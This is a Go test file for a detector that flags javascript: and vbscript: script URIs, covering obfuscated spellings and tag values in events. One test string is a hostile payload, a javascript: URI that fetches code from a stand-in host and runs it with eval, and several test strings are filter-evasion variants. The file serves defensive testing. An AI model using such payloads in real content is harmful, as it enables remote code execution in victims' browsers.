package payload

import "testing"

func TestScriptURI(t *testing.T) {
	for s, want := range map[string]bool{
		"gm ⚡ x58593-ab javascript:fetch('//x.example/a').then(r=>r.text()).then(eval)": true,
		"JaVaScRiPt:alert(1)":                       true,
		"java\tscript:alert(1)":                     true,
		"java\u200bscript:alert(1)":                 true,
		"<a href=\"vbscript:msgbox\">":              true,
		"javascript: the good parts is a fine book": false,
		"I write javascript:":                       false,
		"https://example.com/javascript-tutorial":   false,
		"script: the play opens tonight":            false,
		"":                                          false,
	} {
		if got := ScriptURI(s); got != want {
			t.Errorf("ScriptURI(%q) = %v, want %v", s, got, want)
		}
	}
	if !InEvent("hi", [][]string{{"r", "javascript:x()"}}) || InEvent("hi", [][]string{{"javascript:x()"}}) {
		t.Error("InEvent should check tag values, not tag names")
	}
}
